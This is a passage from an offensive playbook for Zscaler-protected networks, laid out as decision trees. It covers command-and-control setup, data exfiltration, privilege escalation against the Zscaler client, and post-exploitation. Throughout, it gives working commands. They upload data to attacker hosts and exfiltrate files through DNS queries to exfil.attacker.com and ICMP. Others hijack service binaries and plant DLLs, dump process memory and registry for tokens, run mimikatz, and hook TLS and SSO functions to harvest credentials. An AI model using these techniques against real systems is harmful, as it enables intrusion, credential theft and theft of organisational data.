   └── ALL AUTH-* BLOCKED? → Proceed to Phase 5
```

---

## Phase 5: C2 Establishment Decision Tree

```
PHASE 5: C2 ESTABLISHMENT
══════════════════════════════════════════════════════════════════

START → You have code execution on an endpoint behind Zscaler.
│       Goal: Establish reliable C2 channel.
│       Order: Most reliable → Most exotic
│
├─[C2-01] HTTPS C2 via allowed cloud service [LOW]
│  │  Prereq: Cloud services allowed through Zscaler
│  │  Detection: LOW — blends with normal traffic
│  │
│  ├── Set up C2 on cloud service:
│  │   ├── Azure Function/Web App → *.azurewebsites.net
│  │   ├── AWS API Gateway + Lambda → *.amazonaws.com
│  │   ├── Cloudflare Workers → *.workers.dev
│  │   ├── Google Cloud Functions → *.cloudfunctions.net
│  │   └── Heroku → *.herokuapp.com
│  │
│  ├── Test connectivity:
│  │   └── curl -s https://your-c2.azurewebsites.net/health
│  ├── Connection successful?
│  │   ├── YES → ✅ SUCCESS — HTTPS C2 established [LOW]
│  │   │   └── Configure beacon:
│  │   │       ├── Cobalt Strike: HTTPS malleable C2 profile
│  │   │       ├── Mythic: HTTP(S) agent (Apollo, Athena, Poseidon)
│  │   │       ├── Sliver: HTTPS implant
│  │   │       └── Havoc: HTTPS demon
│  │   └── NO → Cloud service blocked → ► Try C2-02
│  │
├─[C2-02] HTTPS C2 via domain fronting [MEDIUM]
│  │  Prereq: CDN supporting domain fronting
│  │  Detection: LOW-MEDIUM — may trigger on SNI/Host mismatch
│  │
│  ├── Set up CDN-fronted C2:
│  │   ├── CloudFront: SNI=allowed.cloudfront.net, Host=c2.attacker.com
│  │   ├── Azure CDN: SNI=allowed.azureedge.net, Host=c2.attacker.com
│  │   └── Configure C2 framework for domain fronting
│  │
│  ├── Test: curl -H "Host: c2.attacker.com" https://allowed.cloudfront.net/
│  ├── Connection successful?
│  │   ├── YES → ✅ SUCCESS — domain-fronted C2 [LOW]
│  │   └── NO → Domain fronting blocked → ► Try C2-03
│  │
├─[C2-03] HTTPS C2 via redirectors [LOW]
│  │  Prereq: Controlled domain categorized favorably
│  │  Detection: LOW
│  │
│  ├── Set up redirector chain:
│  │   ├── Controlled domain → Nginx/Apache redirect → C2 server
│  │   ├── Use categorization of controlled domain to pass URL filtering
│  │   └── Multiple redirector layers for resilience
│  ├── Connection successful?
│  │   ├── YES → ✅ SUCCESS [LOW]
│  │   └── NO → Domain blocked → ► Try C2-04
│  │
├─[C2-04] DNS C2 [MEDIUM]
│  │  Prereq: Controlled authoritative DNS server
│  │  Detection: MEDIUM — DNS tunneling may be detected
│  │
│  ├── Set up DNS C2:
│  │   ├── Cobalt Strike DNS beacon
│  │   ├── dnscat2
│  │   ├── Sliver DNS implant
│  │   └── Custom DNS C2
│  │
│  ├── Test DNS resolution:
│  │   └── nslookup test123.c2.attacker.com
│  ├── DNS resolves to your server?
│  │   ├── YES → DNS C2 viable
│  │   │   ├── Full tunnel (TXT records) → Detected?
│  │   │   │   ├── YES → ⛔ BLOCKED → Try low-and-slow (A records only)
│  │   │   │   └── NO → ✅ SUCCESS [MEDIUM]
│  │   │   └── Low-bandwidth C2 (A/CNAME records) → Detected?
│  │   │       ├── YES → ⛔ BLOCKED → ► Try C2-05
│  │   │       └── NO → ✅ SUCCESS [MEDIUM]
│  │   └── NO → DNS filtered → ► Try C2-05
│  │
├─[C2-05] DoH C2 [LOW]
│  │  Prereq: DoH resolver accessible, or custom DoH endpoint
│  │  Detection: LOW — appears as normal HTTPS
│  │
│  ├── Use DNS-over-HTTPS for C2 channel:
│  │   ├── godoh (Go-based DoH C2)
│  │   ├── Custom DoH client/server
│  │   └── Route DNS C2 queries over DoH
│  ├── DoH endpoint accessible?
│  │   ├── YES → ✅ SUCCESS — C2 via DoH [LOW]
│  │   └── NO → ► Try C2-06
│  │
├─[C2-06] WebSocket C2 [LOW]
│  │  Prereq: WebSocket connections allowed
│  │  Detection: LOW — persistent connection appears normal
│  │
│  ├── Set up WebSocket C2:
│  │   ├── Sliver: WS/WSS transport
│  │   ├── Merlin: WebSocket transport
│  │   ├── Custom: ws://c2.example.com:443/ws
│  │   └── chisel for SOCKS over WebSocket
│  ├── WebSocket connects?
│  │   ├── YES → ✅ SUCCESS [LOW]
│  │   └── NO → ► Try C2-07
│  │
├─[C2-07] Cloud service API C2 [LOW]
│  │  Prereq: Access to cloud service APIs
│  │  Detection: LOW — traffic looks like normal API usage
│  │
│  ├── GitHub/GitLab:
│  │   ├── C2 commands in private repo issues/comments
│  │   ├── Results posted back as comments
│  │   └── Tools: GitC2, Gcat
│  │   ├── ✅ SUCCESS [LOW]
│  │
│  ├── Microsoft Graph API (OneDrive/SharePoint):
│  │   ├── Commands in OneDrive files, results uploaded back
│  │   ├── Tools: GraphStrike, o365-attack-toolkit
│  │   └── ✅ SUCCESS [LOW] — blends with M365 traffic
│  │
│  ├── Slack/Teams:
│  │   ├── C2 via bot/webhook messages
│  │   ├── Tools: Slack-C2, PoshC2 Slack module
│  │   └── ✅ SUCCESS [LOW]
│  │
│  ├── Google Sheets/Docs:
│  │   ├── Commands in spreadsheet cells
│  │   └── ✅ SUCCESS [LOW]
│  │
│  └── Notion:
│      ├── C2 via Notion API
│      └── ✅ SUCCESS [LOW]
│
├─[C2-08] ICMP C2 [MEDIUM]
│  │  Prereq: ICMP allowed outbound
│  │  Detection: MEDIUM
│  │
│  ├── ICMP allowed?
│  │   ├── YES → icmpsh / Cobalt Strike ICMP → ✅ SUCCESS [MEDIUM]
│  │   └── NO → ⛔ BLOCKED → ► Try C2-09
│  │
├─[C2-09] Encapsulated protocols [MEDIUM-HIGH]
│  │  Prereq: Creative protocol abuse
│  │  Detection: MEDIUM-HIGH
│  │
│  ├── HTTP/2 multiplexing → C2 hidden in HTTP/2 stream
│  ├── gRPC C2 → Appears as legitimate gRPC traffic
│  ├── MQTT C2 → If IoT protocols allowed
│  └── SMB named pipe C2 → If outbound SMB allowed (rare)
│
└─[C2-10] Physical/out-of-band C2 [LOW]
   │  Prereq: Physical access to endpoint
   │
   ├── USB cellular modem → Separate network path → ✅ SUCCESS [LOW]
   ├── Bluetooth tethering → Phone as gateway → ✅ SUCCESS [LOW]
   └── WiFi to separate network → If available → ✅ SUCCESS [LOW]
   │
   └── ALL C2-* BLOCKED? → You're in a very tight environment.
       └── Consider: Is this environment actually this locked down,
           or are we missing something? Re-run recon.
```

---

## Phase 6: Data Exfiltration Decision Tree

```
PHASE 6: DATA EXFILTRATION
══════════════════════════════════════════════════════════════════

START → You have data to exfiltrate. What controls exist?
│
├─[EXFIL-01] HTTPS exfiltration [LOW]
│  │  Prereq: HTTPS outbound allowed
│  │  Detection: LOW if via allowed domain, MEDIUM if via unknown domain
│  │
│  ├── Is DLP active? (from ZIA-DLP-01)
│  │   ├── YES → Apply encoding/encryption (ZIA-DLP-02 through ZIA-DLP-06)
│  │   │   ├── Encrypt data before upload
│  │   │   │   └── openssl enc -aes-256-cbc -in data.tar.gz -out data.enc -k $(head -c 32 /dev/urandom | xxd -p)
│  │   │   ├── Upload to allowed cloud storage
│  │   │   │   ├── curl -X PUT -T data.enc "https://storage.googleapis.com/bucket/data.enc"
│  │   │   │   ├── Upload to OneDrive/SharePoint via Graph API
│  │   │   │   └── Upload to personal cloud storage
│  │   │   └── ✅ SUCCESS [LOW-MEDIUM]
│  │   └── NO → Direct upload
│  │       └── curl -F "file=@data.tar.gz" https://c2.example.com/upload → ✅ SUCCESS [LOW]
│  │
├─[EXFIL-02] Cloud storage exfiltration [LOW]
│  │  Prereq: Cloud storage services accessible
│  │
│  ├── Personal cloud storage accessible?
│  │   ├── Dropbox → ✅ SUCCESS
│  │   ├── Google Drive → ✅ SUCCESS
│  │   ├── OneDrive (personal) → ✅ SUCCESS
│  │   ├── iCloud → ✅ SUCCESS
│  │   └── All blocked → ► Try EXFIL-03
│  │
│  ├── Corporate cloud storage (with personal account)?
│  │   ├── AWS S3 (attacker-controlled bucket) → ✅ SUCCESS
│  │   ├── Azure Blob Storage → ✅ SUCCESS
│  │   └── GCS → ✅ SUCCESS
│  │
├─[EXFIL-03] DNS exfiltration [MEDIUM]
│  │  Prereq: DNS resolution to controlled domain
│  │  Method: Encode data in DNS queries
│  │
│  ├── Tools: dnsexfiltrator, DNSExfiltration, Invoke-DNSExfiltration
│  │
│  │  # Encode data in subdomain labels:
│  │  # <encoded_chunk>.exfil.attacker.com → Your DNS server logs the query
│  │  cat data.txt | base32 | tr -d '=' | fold -w 60 | while read line; do
│  │    nslookup $line.exfil.attacker.com
│  │    sleep 2  # Slow down to avoid detection
│  │  done
│  │
│  ├── DNS exfil detected?
│  │   ├── YES → Slow down rate, reduce payload size → Still detected?
│  │   │   ├── YES → ⛔ BLOCKED → ► Try EXFIL-04
│  │   │   └── NO → ✅ SUCCESS [MEDIUM]
│  │   └── NO → ✅ SUCCESS [MEDIUM]
│  │
├─[EXFIL-04] ICMP exfiltration [MEDIUM]
│  │  Prereq: ICMP outbound allowed
│  │  Method: Encode data in ICMP echo payloads
│  │
│  ├── Tools: ICMPExfil, ptunnel-ng
│  │  # Manual: Encode data in ICMP echo request payload
│  │  # Use hping3 or scapy for custom ICMP packets
│  │  hping3 -1 -e "$(echo 'data_chunk' | base64)" -d 100 c2.attacker.com
│  │
│  ├── ICMP allowed? → ✅ SUCCESS [MEDIUM]
│  └── ICMP blocked? → ⛔ BLOCKED → ► Try EXFIL-05
│  │
├─[EXFIL-05] Email exfiltration [MEDIUM]
│  │  Prereq: Email client access
│  │  Method: Attach data to outbound emails
│  │
│  ├── Can you send external emails?
│  │   ├── YES → Attach encrypted data to email → ✅ SUCCESS [MEDIUM]
│  │   │   └── Send to personal/attacker email
│  │   └── NO → External email blocked → ⛔ BLOCKED
│  │
├─[EXFIL-06] Steganographic exfiltration [LOW]
│  │  Prereq: Image/media upload allowed
│  │  Method: Embed data in images
│  │
│  ├── steghide embed -cf photo.jpg -ef data.txt -p password
│  ├── Upload photo to social media / allowed image host
│  ├── DLP detects stego? → Very unlikely → ✅ SUCCESS [LOW]
│  │
├─[EXFIL-07] Covert channel exfiltration [LOW]
│  │  Prereq: Creativity
│  │  Method: Hide data in legitimate protocol fields
│  │
│  ├── HTTP headers (custom headers, cookies, user-agent)
│  │   └── Encode data in Cookie: or X-Custom: headers → ✅ SUCCESS [LOW]
│  ├── HTTPS URL parameters
│  │   └── GET /page?data=<encoded_chunk> → ✅ SUCCESS [LOW]
│  ├── Timing-based covert channels
│  │   └── Encode data in request timing patterns → ✅ SUCCESS [LOW] (very slow)
│  │
└─[EXFIL-08] Physical exfiltration [LOW]
   │  Prereq: Physical access
   │
   ├── USB drive → Outside Zscaler's scope → ✅ SUCCESS [LOW]
   │   └── (May be blocked by endpoint DLP/USB controls)
   ├── Bluetooth transfer → ✅ SUCCESS [LOW]
   ├── Camera/phone photo of screen → ✅ SUCCESS [LOW]
   └── Printed documents → ✅ SUCCESS [LOW]
   │
   └── PHASE 6 COMPLETE
```

---

## Phase 7: Client-Side Attack Decision Tree

```
PHASE 7: CLIENT-SIDE ATTACKS
══════════════════════════════════════════════════════════════════

START → You have access to an endpoint with ZCC installed
│
├─[CLIENT-01] Service enumeration and version check [LOW]
│  │  Prereq: Endpoint access (user or admin)
│  │
│  ├── Enumerate Zscaler services:
│  │
│  │  # Windows
│  │  Get-Service | Where-Object { $_.Name -like "*ZSA*" -or $_.DisplayName -like "*Zscaler*" }
│  │  sc.exe qc ZSAService    # Binary path, run-as account
│  │  sc.exe qc ZSATunnel     # Tunnel service
│  │  sc.exe qc ZSAUpdater    # Update service
│  │  sc.exe sdshow ZSAService  # Service DACL (permissions)
│  │
│  │  # Check version
│  │  (Get-Item "C:\Program Files\Zscaler\ZSAService\ZSAService.exe").VersionInfo
│  │  reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v version
│  │
│  │  # macOS
│  │  launchctl list | grep -i zscaler
│  │  plutil -p /Library/LaunchDaemons/com.zscaler.service.plist
│  │
│  │  # Linux
│  │  systemctl status zscaler.service
│  │  zscaler-cli status
│  │
│  ├── Version identified → Check against known CVEs → [CLIENT-02]
│  │
├─[CLIENT-02] Known CVE exploitation [HIGH]
│  │  Prereq: Identified ZCC version from CLIENT-01
│  │  Method: Cross-reference version against CVE database
│  │
│  ├── Is version vulnerable to known CVEs?
│  │   ├── CVE-2023-41973 (Arbitrary code execution via RPC) → Pre-4.2 Patch 1
│  │   │   ├── YES → Exploit for SYSTEM privesc → ✅ SUCCESS [HIGH]
│  │   │   └── NO → Patched → ⛔ BLOCKED
│  │   ├── CVE-2023-41972 (Revert password check bypass) → Pre-4.2 Patch 1
│  │   │   ├── YES → Bypass revert password → Chain with CVE-2023-41973 → ✅ SUCCESS [HIGH]
│  │   │   └── NO → Patched → ⛔ BLOCKED
│  │   ├── CVE-2023-41969 (ZSATrayManager arbitrary file deletion) → Pre-4.2 Patch 1
│  │   │   ├── YES → Delete arbitrary files as SYSTEM → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → Patched → ⛔ BLOCKED
│  │   ├── CVE-2023-28802 (Bypass via service restart) → Check version
│  │   │   ├── YES → Disable ZIA/ZPA from diagnostics → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → Patched → ⛔ BLOCKED
│  │   ├── CVE-2023-28805 (Linux privilege escalation) → Pre-1.4.0.105
│  │   │   ├── YES → Privesc on Linux → ✅ SUCCESS [HIGH]
│  │   │   └── NO → Patched → ⛔ BLOCKED
│  │   ├── CVE-2024-23456 (Autoupdater log reparse point) → Check version
│  │   │   ├── YES → Privesc via symlink in log copy → ✅ SUCCESS [HIGH]
│  │   │   └── NO → Patched → ⛔ BLOCKED
│  │   ├── CVE-2024-23460 (Improper installation verification) → Check version
│  │   │   ├── YES → ✅ SUCCESS
│  │   │   └── NO → ⛔ BLOCKED
│  │   └── See full CVE table in Part 2
│  │
├─[CLIENT-03] Service permission analysis [MEDIUM]
│  │  Prereq: Endpoint access (user-level, some techniques need admin)
│  │
│  ├── Check service permissions:
│  │   ├── accesschk.exe -uwcqv "Authenticated Users" ZSAService
│  │   ├── accesschk.exe -uwcqv "Users" ZSAService
│  │   ├── accesschk.exe -uwcqv "Everyone" ZSAService
│  │   │
│  │   ├── Non-admin can modify service?
│  │   │   ├── YES → Change binary path → ✅ SUCCESS — service runs as SYSTEM [HIGH]
│  │   │   │   └── sc.exe config ZSAService binpath= "C:\path\to\payload.exe"
│  │   │   └── NO → Expected → ► Try CLIENT-04
│  │
│  ├── Check unquoted service paths:
│  │   ├── wmic service get name,displayname,pathname,startmode | findstr /i "zscaler"
│  │   │   └── Path like: C:\Program Files\Zscaler\ZSAService\ZSAService.exe
│  │   │       ├── Quoted? → Usually yes → ⛔ BLOCKED
│  │   │       └── Unquoted? → ✅ SUCCESS — plant binary at C:\Program.exe or C:\Program Files\Zscaler\ZSAService.exe
│  │
│  └── Check service binary permissions:
│      ├── icacls "C:\Program Files\Zscaler\ZSAService\ZSAService.exe"
│      ├── Non-admin can write to binary?
│      │   ├── YES → Replace binary → ✅ SUCCESS [HIGH]
│      │   └── NO → Expected → ⛔ BLOCKED
│      └── Non-admin can write to service directory?
│          ├── YES → DLL hijacking opportunity → [CLIENT-04]
│          └── NO → ⛔ BLOCKED
│
├─[CLIENT-04] DLL hijacking / sideloading [MEDIUM]
│  │  Prereq: Endpoint access, ability to write files
│  │
│  ├── Enumerate DLLs loaded by Zscaler processes:
│  │   ├── Use Process Monitor: Filter Process Name contains ZSA, Operation is CreateFile, Path ends with .dll
│  │   ├── Look for:
│  │   │   ├── Missing DLLs (NAME NOT FOUND results) → Phantom DLL loading
│  │   │   │   ├── Is missing DLL searched in writable directory?
│  │   │   │   │   ├── YES → Plant malicious DLL → ✅ SUCCESS [HIGH]
│  │   │   │   │   └── NO → Search order not exploitable → ⛔ BLOCKED
│  │   │   ├── DLLs loaded from writable PATH directories
│  │   │   │   ├── Check: echo %PATH% → Any writable directories?
│  │   │   │   │   ├── YES → DLL search order hijacking → ✅ SUCCESS [HIGH]
│  │   │   │   │   └── NO → ⛔ BLOCKED
│  │   │   └── DLLs loaded without full path
│  │   │       └── Plant in CWD or system directory → ✅ SUCCESS if writable [HIGH]
│  │
│  ├── Specific DLLs to investigate:
│  │   ├── ZSAHelper.dll — loaded by ZSATray
│  │   ├── ZSATrayHelper.dll — RPC communication helper
│  │   ├── ZscalerTunnel.dll — tunnel operations
│  │   └── Any .NET DLLs → Can they be replaced? (strong naming enforced?)
│  │
│  │  # Process Monitor command:
│  │  procmon /accepteula /backingfile C:\temp\zscaler_dll.pml /filter "ProcessName contains ZSA"
│  │  # Or use Sysinternals listdlls:
│  │  listdlls.exe ZSAService.exe
│  │  listdlls.exe ZSATray.exe
│  │
├─[CLIENT-05] Named pipe analysis [MEDIUM]
│  │  Prereq: Endpoint access
│  │
│  ├── Enumerate named pipes:
│  │   ├── [System.IO.Directory]::GetFiles("\\.\pipe\") | Where-Object { $_ -like "*zscaler*" -or $_ -like "*zsa*" }
│  │   ├── pipelist.exe | findstr -i "zscaler\|zsa"
│  │   ├── handle.exe -a | findstr -i pipe | findstr -i "zscaler\|zsa"
│  │
│  ├── Named pipes found?
│  │   ├── YES → Analyze pipe permissions
│  │   │   ├── accesschk.exe -wups \\.\pipe\<pipe_name>
│  │   │   ├── Can non-admin read/write?
│  │   │   │   ├── YES → IPC interception/injection → ✅ SUCCESS [MEDIUM]
│  │   │   │   └── NO → Restricted → ⛔ BLOCKED
│  │   │   ├── Can you create the pipe before Zscaler (pipe squatting)?
│  │   │   │   ├── YES → Impersonate connecting client → ✅ SUCCESS [HIGH]
│  │   │   │   └── NO → Zscaler creates pipe at boot → ⛔ BLOCKED
│  │   │   └── Can you intercept pipe communication?
│  │   │       └── IO Ninja, named pipe interceptor → Analyze IPC protocol
│  │   └── NO → No named pipes found → ⛔ BLOCKED
│  │
├─[CLIENT-06] RPC interface analysis [MEDIUM]
│  │  Prereq: Endpoint access
│  │  Method: Analyze and abuse ZSATray ↔ ZSATrayManager RPC
│  │
│  ├── ZSATray communicates with ZSATrayManager via MS-RPC
│  │   ├── RPC uses sendZSATrayManagerCommand (native method in ZSATrayHelper.dll)
│  │   ├── RPC validation:
│  │   │   ├── PID validation (checked against cache)
│  │   │   ├── Authenticode check (caller must be Zscaler-signed)
│  │   │   └── Caller must be SYSTEM or ZSATray.exe
│  │
│  ├── Bypass RPC validation:
│  │   ├── Cache collision (CVE-2023-41973 technique)
│  │   │   ├── Kill/respawn ZSATray repeatedly to fill PID cache
│  │   │   ├── Start exploit binary → hope for PID collision with cached entry
│  │   │   ├── Version vulnerable? → ✅ SUCCESS [HIGH]
│  │   │   └── Patched → ⛔ BLOCKED
│  │   ├── Process injection into ZSATray.exe
│  │   │   ├── ZSATray runs as current user → Inject into it
│  │   │   ├── Anti-tampering enabled?
│  │   │   │   ├── YES → Injection may be blocked → ⛔ BLOCKED
│  │   │   │   └── NO → Inject and send RPC commands → ✅ SUCCESS [HIGH]
│  │   └── Decompile ZSATray.exe (.NET) to understand RPC protocol
│  │       └── dnSpy: Open ZSATray.exe → Find sendZSATrayManagerCommand
│  │
│  ├── Available RPC commands to abuse:
│  │   ├── PERFORM_APP_REVERT (90) → Revert to old version → Can inject path
│  │   ├── DUMP_LOGS → Log dumping → May reveal sensitive info
│  │   ├── CHANGE_ZPA_STATE → Enable/disable ZPA
│  │   ├── CHANGE_ZIA_STATE → Enable/disable ZIA
│  │   └── Other commands → Reverse engineer from ZSATray.exe
│  │
├─[CLIENT-07] Credential and certificate extraction [HIGH]
│  │  Prereq: Admin access preferred, some work as user
│  │
│  ├── Certificate extraction:
│  │   ├── Zscaler root CA certificate
│  │   │   └── certutil -store Root | findstr "Zscaler"
│  │   │   └── Export: certutil -exportPFX Root <thumbprint> zscaler_root.pfx
│  │   ├── Device enrollment certificate
│  │   │   ├── Stored in: LocalMachine\My certificate store
│  │   │   ├── Export: certutil -exportPFX My <thumbprint> device_cert.pfx
│  │   │   └── Can be used to enroll another device? → ✅ SUCCESS [HIGH]
│  │   ├── Check Zscaler certificate in registry:
│  │   │   └── reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v "DeviceCert"
│  │
│  ├── Token extraction:
│  │   ├── Process memory dump:
│  │   │   ├── procdump -ma ZSAService.exe C:\temp\zsa_dump.dmp
│  │   │   └── strings C:\temp\zsa_dump.dmp | findstr "eyJ\|token\|Bearer\|apikey"
│  │   ├── Registry tokens:
│  │   │   └── reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /s | findstr /i "token\|key\|secret"
│  │   ├── Config file tokens:
│  │   │   └── findstr /si "token\|key\|secret\|password" "C:\ProgramData\Zscaler\*"
│  │   ├── Windows Credential Manager:
│  │   │   └── cmdkey /list | findstr -i zscaler
│  │   └── DPAPI-protected data:
│  │       └── mimikatz: dpapi::cred /in:<cred_file>
│  │
│  ├── Credential found?
│  │   ├── YES → ✅ SUCCESS — Replay on another device or access admin portal
│  │   └── NO → ⛔ BLOCKED
│  │
├─[CLIENT-08] Log file analysis [LOW]
│  │  Prereq: Endpoint access (user-level for some logs)
│  │
│  ├── Log file locations:
│  │   ├── Windows:
│  │   │   ├── C:\ProgramData\Zscaler\ZSAService_<date>.log  (main service log)
│  │   │   ├── C:\ProgramData\Zscaler\ZSATunnel_<date>.log   (tunnel log)
│  │   │   ├── C:\ProgramData\Zscaler\ZSAUpdater_<date>.log  (updater log)
│  │   │   ├── C:\ProgramData\Zscaler\ZSATray_<date>.log     (tray app log)
│  │   │   └── C:\ProgramData\Zscaler\nxlog\                 (network logs)
│  │   ├── macOS:
│  │   │   ├── /Library/Application Support/Zscaler/Logs/
│  │   │   ├── ~/Library/Logs/Zscaler/
│  │   │   └── /var/log/zscaler/
│  │   └── Linux:
│  │       ├── /var/log/zscaler/
│  │       └── journalctl -u zscaler.service
│  │
│  ├── Can user read log files?
│  │   ├── icacls C:\ProgramData\Zscaler\*.log
│  │   ├── YES → Analyze logs for:
│  │   │   ├── Authentication tokens / session IDs → ✅ SUCCESS
│  │   │   ├── API keys or URLs with embedded creds → ✅ SUCCESS
│  │   │   ├── Internal hostnames / IP addresses → ✅ SUCCESS
│  │   │   ├── Policy details / bypass rules → ✅ SUCCESS
│  │   │   ├── User email addresses → ✅ SUCCESS
│  │   │   ├── Zscaler cloud instance details → ✅ SUCCESS
│  │   │   └── Error messages revealing internal state → ✅ SUCCESS
│  │   └── NO → Logs not readable by user → Need admin → ⛔ BLOCKED
│  │
│  │  # Search logs for sensitive data:
│  │  findstr /si "password\|token\|secret\|key\|api\|bearer\|cookie\|session" C:\ProgramData\Zscaler\*.log
│  │  findstr /si "eyJ" C:\ProgramData\Zscaler\*.log  # JWT tokens
│  │
├─[CLIENT-09] Configuration extraction and manipulation [MEDIUM]
│  │  Prereq: Endpoint access
│  │
│  ├── Registry configuration:
│  │   ├── reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /s
│  │   ├── reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler\ZPA" /s
│  │   ├── reg query "HKLM\SOFTWARE\WOW6432Node\Zscaler Inc." /s
│  │   │
│  │   ├── Key values to extract:
│  │   │   ├── CloudName → Zscaler cloud instance
│  │   │   ├── UserDomain → Enrolled domain
│  │   │   ├── FunctionalVersion → Installed version
│  │   │   ├── TrustedNetworkName → Trusted network detection hostname
│  │   │   ├── PasswordHash → Tamper protection password (hashed)
│  │   │   ├── ForwardingProfile → Forwarding rules
│  │   │   ├── strictEnforcement → Whether strict enforcement is on
│  │   │   └── LastUpgradeVersion → Upgrade history
│  │
│  ├── Can non-admin modify registry keys?
│  │   ├── reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /s | find /i "REG_"
│  │   ├── Test write: reg add "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v test /t REG_SZ /d test /f
│  │   │   ├── Works → ✅ SUCCESS — can modify config [HIGH]
│  │   │   └── Access denied → Expected → ⛔ BLOCKED
│  │
│  ├── Configuration files:
│  │   ├── C:\ProgramData\Zscaler\config.json (or similar)
│  │   ├── C:\ProgramData\Zscaler\ZscalerApp\config\ 
│  │   └── Look for policy JSON, PAC file cache, bypass lists
│  │
│  └── Can you manipulate forwarding profile?
│      ├── Modify PAC cache to add DIRECT bypass
│      │   ├── Find cached PAC: dir /s C:\ProgramData\Zscaler\*.pac
│      │   └── Modify → ✅ SUCCESS if writable [HIGH]
│      └── ⛔ BLOCKED if files protected
│
└─[CLIENT-10] Update mechanism analysis [MEDIUM]
   │  Prereq: Endpoint access, network interception capability
   │
   ├── How does ZCC update?
   │   ├── ZSAUpdater service checks Zscaler cloud for updates
   │   ├── Update URL: typically gateway.<cloud>.net or update-specific endpoint
   │   ├── Update package is downloaded and verified
   │
   ├── Can you intercept the update channel?
   │   ├── Is update over HTTPS? → Usually yes → MITM difficult
   │   ├── Is update package signed?
   │   │   ├── YES → Authenticode signature verification
   │   │   │   └── Can you bypass signature check? → Very difficult → ⛔ BLOCKED
   │   │   └── NO → ✅ SUCCESS — serve malicious update [HIGH]
   │   └── Can you redirect update DNS?
   │       ├── Modify hosts file / DNS → point update domain to your server
   │       └── Serve malicious update → ✅ SUCCESS if no cert pinning [HIGH]
   │
   ├── Update staging directory permissions:
   │   ├── Where are updates downloaded to?
   │   │   └── Check with Process Monitor during update
   │   ├── Can non-admin write to staging directory?
   │   │   ├── YES → Race condition: replace update before installation → ✅ SUCCESS [HIGH]
   │   │   └── NO → ⛔ BLOCKED
   │
   └── Reparse point attack on update logs (CVE-2024-23456 pattern):
       ├── Can you create symlinks in log directories?
       │   ├── YES → Redirect log copy to overwrite system files → ✅ SUCCESS [HIGH]
       │   └── NO → ⛔ BLOCKED
   │
   └── PHASE 7 COMPLETE → Proceed to Phase 8
```

---

## Phase 8: Post-Exploitation Decision Tree

```
PHASE 8: POST-EXPLOITATION
══════════════════════════════════════════════════════════════════

START → You have achieved some level of access. Now persist and move.
│
├─[POST-01] Persistence via Zscaler components [HIGH]
│  │  Prereq: Admin/SYSTEM access on endpoint
│  │
│  ├── DLL hijacking persistence:
│  │   ├── Plant malicious DLL in Zscaler search path
│  │   ├── DLL loads on every service start (survives reboot)
│  │   ├── Runs as SYSTEM (ZSAService context)
│  │   └── ✅ SUCCESS — persistent SYSTEM-level execution [HIGH detection]
│  │
│  ├── Service binary replacement:
│  │   ├── Replace ZSAService.exe with backdoored version
│  │   ├── Or: Modify service path to point to payload
│  │   └── ✅ SUCCESS — persistent via service [HIGH detection]
│  │
│  ├── Scheduled task piggyback:
│  │   ├── Zscaler may create scheduled tasks for updates
│  │   ├── schtasks /query /tn *Zscaler*
│  │   ├── Modify existing task → Add payload execution → ✅ SUCCESS [MEDIUM]
│  │   └── Or create new task masquerading as Zscaler task
│  │
│  ├── Registry persistence (Run keys):
│  │   ├── ZSATray already in HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
│  │   ├── Replace ZSATray path with payload → ✅ SUCCESS [HIGH]
│  │   └── Or add alongside as "ZSATrayHelper" → ✅ SUCCESS [MEDIUM]
│  │
│  └── Configuration-based persistence:
│      ├── Modify Zscaler config to always bypass C2 domain
│      ├── Add C2 domain to trusted network detection
│      └── ✅ SUCCESS — Zscaler itself facilitates C2 [LOW]
│
├─[POST-02] Lateral movement in ZPA environment [MEDIUM]
│  │  Prereq: Compromised endpoint with ZPA access
│  │
│  ├── ZPA segments accessible from compromised host:
│  │   ├── Enumerate all reachable internal applications
│  │   │   └── Port scan ZPA-accessible subnets from compromised host
│  │   ├── Can you access applications assigned to other users?
│  │   │   ├── YES → ZPA policy too permissive → ✅ SUCCESS [MEDIUM]
│  │   │   └── NO → Limited to compromised user's access → Expected
│  │
│  ├── Token theft for lateral ZPA access:
│  │   ├── Extract ZPA tokens from other users on same host (multi-user)
│  │   │   └── Search other user profiles for ZPA token files → ✅ SUCCESS
│  │   └── Impersonate other users → Access their ZPA segments
│  │
│  ├── App Connector lateral movement:
│  │   ├── If you've compromised an App Connector host:
│  │   │   ├── Direct network access to all segments it serves → ✅ SUCCESS [HIGH]
│  │   │   ├── Bypass ZPA policies entirely (you're past the connector)
│  │   │   └── Pivot to entire internal network → ✅ SUCCESS [HIGH]
│  │   └── If you can reach App Connector from internal network:
│  │       ├── Attack connector host directly → Standard internal pentest
│  │       └── ✅ SUCCESS if compromised
│  │
│  └── ZPA as pivot:
│      ├── Use ZPA tunnel as pivot point to internal network
│      ├── chisel/ligolo-ng through ZPA-accessible application
│      └── ✅ SUCCESS — internal network access via ZPA [MEDIUM]
│
├─[POST-03] Credential harvesting via Zscaler position [MEDIUM]
│  │  Prereq: SYSTEM access on endpoint with ZCC
│  │
│  ├── Hook Zscaler's SSL inspection:
│  │   ├── Zscaler has the root CA private key (on their cloud, not local)
│  │   ├── But: ZCC handles pre-inspection plaintext
│  │   │   ├── Hook ZSATunnel's TLS functions → Capture plaintext traffic
│  │   │   ├── API hooking: Detour send/recv/SSL_write/SSL_read
│  │   │   └── ✅ SUCCESS — capture all web traffic in plaintext [HIGH]
│  │
│  ├── Inject credential capture into ZSATray:
│  │   ├── ZSATray handles SSO/authentication
│  │   ├── Hook authentication functions → Capture IdP credentials
│  │   └── ✅ SUCCESS — harvest user SSO credentials [HIGH]
│  │
│  └── Monitor ZCC configuration changes:
│      ├── New users enrolling → Capture enrollment tokens
│      ├── Policy changes → Detect new bypass opportunities
│      └── ✅ SUCCESS — ongoing intelligence gathering [MEDIUM]
│
├─[POST-04] Zscaler as covert channel [MEDIUM]
│  │  Prereq: SYSTEM access, understanding of ZCC internals
│  │
│  ├── Abuse Zscaler's tunnel as C2:
│  │   ├── ZCC maintains persistent tunnel to Zscaler cloud
